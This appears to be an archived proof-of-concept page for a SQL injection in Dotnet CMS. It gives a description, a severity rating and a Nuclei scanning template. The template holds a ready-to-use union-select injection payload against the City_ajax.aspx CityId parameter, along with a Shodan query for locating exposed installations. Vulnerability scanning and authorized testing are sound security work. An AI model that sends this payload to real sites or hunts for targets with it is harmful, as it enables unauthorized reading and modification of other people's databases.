---
title: 'dotnetcms-sqli: Dotnet CMS - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Dotnet CMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/dotnetcms-sqli.yaml
biupoc_url: https://poc.biu.life/ti/_cQqScm7XUMJtRtArsrMMeALhJ0c9OCoEHy5D9Ys8I_iy1cO7XdIn0_uxYgvGyL5UwMsrd4LINEcWLTJhLA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/dotnetcms-sqli.yaml
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/dotnetcms-sqli.yaml
- https://cve.imfht.com/poc_detail/5c901a2391821122de7bdb530b91a0960bc55334
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://github.com/projectdiscovery/nuclei-templates/commits?after=9b6fed937f81d63fc5ae4de37b480796cc8ba278+69
---

# dotnetcms-sqli: Dotnet CMS - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_cQqScm7XUMJtRtArsrMMeALhJ0c9OCoEHy5D9Ys8I_iy1cO7XdIn0_uxYgvGyL5UwMsrd4LINEcWLTJhLA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Dotnet CMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Dotnet CMS contains a SQL injection vulnerability. An attacker can possibly obtain sensitive information from a database, modify data, and execute unauthorized administrative operations in the context of the affected site.

## PoC

```yaml
id: dotnetcms-sqli

info:
  name: Dotnet CMS - SQL Injection
  author: ritikchaddha
  severity: critical
  description: Dotnet CMS contains a SQL injection vulnerability. An attacker can possibly obtain sensitive information from a database, modify data, and execute unauthorized administrative operations in the context of the affected site.
  reference:
    - https://www.cnblogs.com/rebeyond/p/4951418.html
    - http://wy.zone.ci/bug_detail.php?wybug_id=wooyun-2015-0150742
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.html:"dotnetcms"
  tags: dotnetcms,dotnet,sqli,intrusive,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/user/City_ajax.aspx?CityId=33'union%20select%20sys.fn_sqlvarbasetostr(HashBytes('MD5','{{randstr}}')),2--"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '{{md5("{{randstr}}")}}'

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100b17b735edf522079dafaebed59388fe562c9623ac4806483bbfd5aa1f4dd12f1022100d279bc64d78ac9a4f549cd80c7b7261a33c5cae753bbd1f0ed2b7f1c80e0671f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_dotnetcms-sqli-dotnet-cms-sql-injection.yaml`](../../pocs/2025/2025_dotnetcms-sqli-dotnet-cms-sql-injection.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/dotnetcms-sqli.yaml
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/dotnetcms-sqli.yaml
- https://cve.imfht.com/poc_detail/5c901a2391821122de7bdb530b91a0960bc55334
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://github.com/projectdiscovery/nuclei-templates/commits?after=9b6fed937f81d63fc5ae4de37b480796cc8ba278+69
